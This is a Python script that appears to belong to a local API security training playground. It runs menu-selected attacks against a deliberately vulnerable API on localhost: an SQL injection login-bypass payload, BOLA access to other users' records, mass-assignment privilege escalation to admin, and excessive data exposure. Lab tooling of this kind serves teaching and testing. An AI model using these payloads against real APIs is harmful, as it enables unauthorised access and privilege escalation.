#!/usr/bin/env python3
import requests
import json
import sys

API = "http://localhost:8001/vulnerable"

ATTACKS = [
    {
        "name": "SQL Injection (Login Bypass)",
        "desc": "Bypass login using SQL injection payload.",
        "func": "attack_sql_injection"
    },
    {
        "name": "BOLA (Broken Object Level Authorization)",
        "desc": "Access another user's data by ID.",
        "func": "attack_bola"
    },
    {
        "name": "Mass Assignment (Privilege Escalation)",
        "desc": "Update profile and escalate to admin.",
        "func": "attack_mass_assignment"
    },
    {
        "name": "Excessive Data Exposure",
        "desc": "View profile and see sensitive data.",
        "func": "attack_data_exposure"
    }
]

def attack_sql_injection():
    print("\n[SQL Injection] Attempting login bypass...")
    payload = {"username": "admin' OR '1'='1' --", "password": "anything"}
    r = requests.post(f"{API}/auth/login", json=payload)
    print(f"Status: {r.status_code}")
    print(json.dumps(r.json(), indent=2))

def attack_bola():
    print("\n[BOLA] Accessing another user's data...")
    attacker = {"username": "admin", "password": "admin"}
    r = requests.post(f"{API}/auth/login", json=attacker)
    if not r.ok:
        print("Login failed.")
        return
    token = r.json().get("access_token")
    user_id = input("Enter victim user ID to access (e.g. 1): ").strip()
    r2 = requests.get(f"{API}/users/{user_id}", headers={"Authorization": f"Bearer {token}"})
    print(f"Status: {r2.status_code}")
    print(json.dumps(r2.json(), indent=2))

def attack_mass_assignment():
    print("\n[Mass Assignment] Escalating privileges...")
    creds = {"username": "victim", "password": "password123"}
    r = requests.post(f"{API}/auth/login", json=creds)
    if not r.ok:
        print("Login failed.")
        return
    token = r.json().get("access_token")
    update = {"full_name": "Hacker", "bio": "I am admin now", "is_admin": True, "role": "admin"}
    r2 = requests.put(f"{API}/users/profile", json=update, headers={"Authorization": f"Bearer {token}"})
    print(f"Status: {r2.status_code}")
    print(json.dumps(r2.json(), indent=2))

def attack_data_exposure():
    print("\n[Data Exposure] Viewing profile...")
    creds = {"username": "victim", "password": "password123"}
    r = requests.post(f"{API}/auth/login", json=creds)
    if not r.ok:
        print("Login failed.")
        return
    token = r.json().get("access_token")
    r2 = requests.get(f"{API}/users/profile", headers={"Authorization": f"Bearer {token}"})
    print(f"Status: {r2.status_code}")
    print(json.dumps(r2.json(), indent=2))

def main():
    print("\nAPI Security Playground - Vulnerability Tester\n")
    for i, atk in enumerate(ATTACKS, 1):
        print(f"{i}. {atk['name']} - {atk['desc']}")
    print("0. Exit")
    try:
        choice = int(input("\nSelect an attack to run: "))
    except Exception:
        print("Invalid input.")
        return
    if choice == 0:
        print("Goodbye!")
        return
    if 1 <= choice <= len(ATTACKS):
        func = globals()[ATTACKS[choice-1]["func"]]
        func()
    else:
        print("Invalid choice.")

if __name__ == "__main__":
    main()
